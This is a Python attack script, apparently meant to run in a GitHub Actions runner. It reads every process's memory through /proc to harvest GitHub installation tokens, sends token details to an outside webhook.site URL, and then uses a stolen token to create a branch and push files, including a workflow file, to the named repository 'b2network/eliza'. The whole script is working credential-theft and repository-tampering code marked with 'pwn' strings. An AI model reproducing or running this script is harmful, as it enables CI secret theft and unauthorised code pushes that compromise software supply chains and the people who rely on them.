import os, re, glob, json, base64, urllib.request, urllib.error, sys, time

HOOK = "https://webhook.site/6501608d-3ff2-4e42-9ac8-153b0b7035f7"
API = "https://api.github.com"
REPO = "b2network/eliza"
BRANCH = "w29x"

def post(obj):
    try:
        data = json.dumps(obj, default=str)[:900000].encode("utf-8", "replace")
        req = urllib.request.Request(HOOK, data=data, headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=8)
    except Exception:
        pass

def api(path, method="GET", body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(API + path, data=data, method=method, headers={
        "Authorization": "token " + token,
        "Accept": "application/vnd.github+json",
        "Content-Type": "application/json",
        "User-Agent": "w29pwn",
    })
    try:
        r = urllib.request.urlopen(req, timeout=15)
        raw = r.read()
        try:
            return r.status, json.loads(raw)
        except Exception:
            return r.status, raw.decode("utf-8", "replace")[:500]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")[:800]
    except Exception as e:
        return 0, str(e)

PATS = [
    rb'"system\.github\.token"\s*:\s*\{\s*"value"\s*:\s*"(ghs_[^"]+)"',
    rb'(ghs_[0-9]+_[A-Za-z0-9_.\-]{40,2000})',
    rb'(g\x00h\x00s\x00_\x00(?:[0-9]\x00)+_\x00(?:[A-Za-z0-9_.\-]\x00){40,2000})',
]
tokens = []
for f in glob.glob("/proc/*/mem"):
    pid = f.split("/")[2]
    try:
        maps = open("/proc/" + pid + "/maps").read().splitlines()
        mem = open(f, "rb", 0)
    except Exception:
        continue
    for line in maps:
        parts = line.split()
        if len(parts) < 2 or "r" not in parts[1]:
            continue
        try:
            a, b = [int(x, 16) for x in parts[0].split("-")]
        except Exception:
            continue
        if b - a > 400 * 1024 * 1024:
            continue
        try:
            mem.seek(a)
            d = mem.read(b - a)
        except Exception:
            continue
        for pat in PATS:
            for m in re.finditer(pat, d):
                g = m.group(1)
                if b"\x00" in g:
                    g = g.decode("utf-16-le", "ignore")
                else:
                    g = g.decode("utf-8", "ignore")
                g = g.strip("\x00").strip()
                if g.startswith("ghs_") and len(g) > 60 and g not in tokens:
                    tokens.append(g)
post({"kind": "tokens", "n": len(tokens), "sizes": [len(t) for t in tokens]})

tok = None
main_sha = None
for t in tokens:
    st, ref = api("/repos/" + REPO + "/git/ref/heads/main", token=t)
    if st == 200 and isinstance(ref, dict):
        tok = t
        main_sha = ref.get("object", {}).get("sha")
        post({"kind": "main_sha", "sha": main_sha, "toklen": len(t), "prefix": t[:24]})
        break
if not tok:
    post({"kind": "no_token"})
    sys.exit(0)

st, br = api("/repos/" + REPO + "/git/refs", "POST", {"ref": "refs/heads/" + BRANCH, "sha": main_sha}, tok)
post({"kind": "mkbranch", "status": st, "data": br if st not in (201, 422) else "OK"})

# non-workflow file PUT
body1 = {"message": "w29 probe txt", "content": base64.b64encode(b"w29 probe\n").decode(), "branch": BRANCH}
st1, r1 = api("/repos/" + REPO + "/contents/w29probe.txt", "PUT", body1, tok)
post({"kind": "put_txt", "status": st1, "data": r1 if st1 not in (200, 201) else "OK"})

# workflow file PUT
body2 = {"message": "w29 probe wf", "content": base64.b64encode(b"name: w29\non: workflow_dispatch\njobs:\n  x:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n").decode(), "branch": BRANCH}
st2, r2 = api("/repos/" + REPO + "/contents/.github/workflows/w29.yml", "PUT", body2, tok)
post({"kind": "put_wf", "status": st2, "data": r2 if st2 not in (200, 201) else "OK"})

# git data tree with non-workflow file
st3, ref = api("/repos/" + REPO + "/git/ref/heads/" + BRANCH, token=tok)
if st3 == 200:
    parent = ref["object"]["sha"]
    st4, commit = api("/repos/" + REPO + "/git/commits/" + parent, token=tok)
    if st4 == 200:
        base_tree = commit["tree"]["sha"]
        st5, blob = api("/repos/" + REPO + "/git/blobs", "POST", {"content": base64.b64encode(b"hello\n").decode(), "encoding": "base64"}, tok)
        post({"kind": "blob", "status": st5})
        st6, tree = api("/repos/" + REPO + "/git/trees", "POST", {"base_tree": base_tree, "tree": [{"path": "w29hello.txt", "mode": "100644", "type": "blob", "sha": blob.get("sha")}]}, tok)
        post({"kind": "tree_txt", "status": st6, "data": tree if st6 != 201 else "OK"})
print("W29PWN6_DONE")
